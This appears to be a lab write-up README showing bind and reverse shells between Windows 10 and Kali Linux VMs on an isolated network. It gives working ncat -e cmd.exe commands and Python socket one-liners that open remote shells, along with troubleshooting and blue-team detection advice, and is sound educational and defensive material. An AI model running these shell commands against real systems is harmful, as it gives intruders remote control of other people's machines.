# Bind & Reverse Shell Lab (Windows 10 & Kali Linux)

> **Disclaimer:** This project was conducted strictly for educational purposes inside an isolated local virtual network (VirtualBox NAT Network). Do not use these techniques on systems without explicit authorization.

## Objective
To demonstrate the mechanics of **bind shells** and **reverse shells** across Windows and Linux environments, analyze how firewalls handle inbound vs. outbound traffic, and troubleshoot cross-platform shell compatibility issues.

## Lab Environment
* **Virtualization:** Oracle VM VirtualBox (Isolated NAT Network)
* **Linux Host (Kali Linux):** `10.0.2.15`
* **Windows Host (Windows 10):** `10.0.2.4`
* **Tools Used:** Ncat (Nmap), Netcat (`nc`), Python 3 (`socket`, `subprocess`, `os`)

**Prerequisites**

Make sure that both your VMs such as Kali Linux and Windows 10 VM can see or communicate with each other, make sure that the network adapter of both VMs are set to NAT Network.

## Why use NAT Network?

Setting both virtual machines to **NAT Network** places them on the same isolated private subnet while still allowing outbound internet access for updates and tool installations. This blocks unsolicited inbound traffic from your external host network, ensuring all shell sessions and testing remain safely contained inside the lab environment.

## Make sure netcat (nc.exe) are installed in both Kali and Windows 10.
Last thing is to make sure to install/download netcat which is nc.exe, if you haven't yet heres the netcat file that you can use and go inside this repository.
[diegocr/netcat on GitHub](https://github.com)

<img width="1245" height="105" alt="image" src="https://github.com/user-attachments/assets/b268cfc9-5368-401b-8ba7-1230b2cbbda0" />


--------------------------------------------------------------------------------------------------------------------------------------------------------------------

## Lab Walkthrough

### 1. Reverse Shell: Windows 10 Target ➜ Kali Linux Attacker
* **Setup:** Configured Windows Defender Firewall rules and used `ncat.exe` to execute `cmd.exe` back to the attacker's IP.
* **Kali Listener:**
  ```bash
  nc -lvp 8080
  ```
  <img width="975" height="469" alt="image" src="https://github.com/user-attachments/assets/db26cd2d-12fc-46e9-acf9-3de4a6648216" />

* **Windows Payload:**
  ```cmd
  "C:\Program Files (x86)\Nmap\ncat.exe" 10.0.2.15 8080 -e cmd.exe
  ```
<img width="975" height="469" alt="image" src="https://github.com/user-attachments/assets/a41cbc4e-acc6-480b-b8e8-d6a1be0f1d26" />
### Output
<img width="975" height="463" alt="image" src="https://github.com/user-attachments/assets/1b305b64-4d89-4d55-a5fe-52c29e91b932" />


### 2. Reverse Shell: Kali Linux Target ➜ Windows 10 Attacker
* **Windows Listener:**
  ```cmd
  ncat -lvp 8080
  ```
  <img width="975" height="464" alt="image" src="https://github.com/user-attachments/assets/422748b7-f2da-4bef-ad62-e193a557a409" />

* **Kali Python Payload:**
  ```bash
  python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.2.4",8080));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"])'
  ```
  <img width="975" height="469" alt="image" src="https://github.com/user-attachments/assets/eaea1e13-1e4d-4903-b6a6-acc6be0fc410" />

### Output
<img width="975" height="471" alt="image" src="https://github.com/user-attachments/assets/86280167-1672-40ee-a65f-253ba97a6d8a" />
<img width="975" height="468" alt="image" src="https://github.com/user-attachments/assets/d24aa75e-3996-4488-850f-a664eeae5d42" />
<img width="975" height="467" alt="image" src="https://github.com/user-attachments/assets/6c8e951d-6d2a-4aad-83f3-19578e72cdf8" />
<img width="975" height="468" alt="image" src="https://github.com/user-attachments/assets/9b9cc98c-5a54-4e1e-91bf-2b4c850ec31d" />


### 3. Bind Shell: Windows 10 Target ⬅ Kali Linux Attacker
* **Windows Listener (Bound to port 8080):**
  ```cmd
  "C:\Program Files (x86)\Nmap\ncat.exe" -lvp 8080 -e cmd.exe
  ```
  <img width="975" height="466" alt="image" src="https://github.com/user-attachments/assets/bb0fc223-0459-4ac8-bfc9-675164ca00d6" />

* **Kali Connection:**
  ```bash
  ncat 10.0.2.4 8080
  ```
  <img width="975" height="463" alt="image" src="https://github.com/user-attachments/assets/8730e6e8-75a1-4e33-94f7-1a086ea7115b" />


### 4. Bind Shell: Kali Linux Target ⬅ Windows 10 Attacker
* **Kali Python Listener (Bound to port 4444):**
  ```bash
  python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.bind(("0.0.0.0",4444));s.listen(1);c,a=s.accept();os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);p=subprocess.call(["/bin/bash","-i"])'
  ```
  <img width="975" height="464" alt="image" src="https://github.com/user-attachments/assets/3d0c20e0-6b00-43f9-9302-45d6eccbb616" />

* **Windows PowerShell Connection:**
  ```powershell
  ncat 10.0.2.15 4444
  ```
<img width="975" height="465" alt="image" src="https://github.com/user-attachments/assets/d86424ac-ebed-4c9f-a521-6ddf7b85334f" />
### Result
<img width="975" height="451" alt="image" src="https://github.com/user-attachments/assets/cde42d6d-5475-4173-9e82-2f7557088266" />


---

## Key Challenges & Troubleshooting
1. **Windows Netcat (`nc`) Limitations:** Standard `nc.exe` builds often lack the `-e` execution flag or trigger immediate Defender blocks. Resolved by using `ncat.exe` via Nmap and specifying the full executable path.
2. **Kali Shell Compatibility (`/dev/tcp`):** Kali's default `zsh` shell does not natively support Bash's `/dev/tcp` redirection. Resolved by writing a Python 3 socket script to redirect `stdin`, `stdout`, and `stderr` to `/bin/bash`.
3. **Carriage Return (`\r`) Parsing Errors:** Connecting from Windows PowerShell/CMD to a basic Linux `nc` listener caused `command not found` errors due to Windows CRLF (`\r\n`) line endings. Using a Python socket listener cleanly handled the interactive `/bin/bash` session.

## Defensive Takeaways (Blue Team Perspective)
* **Egress Filtering:** Reverse shells succeed because firewalls typically allow outbound traffic on common ports (like `8080` or `443`). Strict outbound firewall rules limit unauthorized C2 callbacks.
* **Endpoint Detection:** Monitoring process creation chains (e.g., `ncat.exe` or `python3` spawning `cmd.exe` or `/bin/bash`) and inspecting active network sockets (`netstat -ano` or `ss -antp`) helps detect active shell sessions.
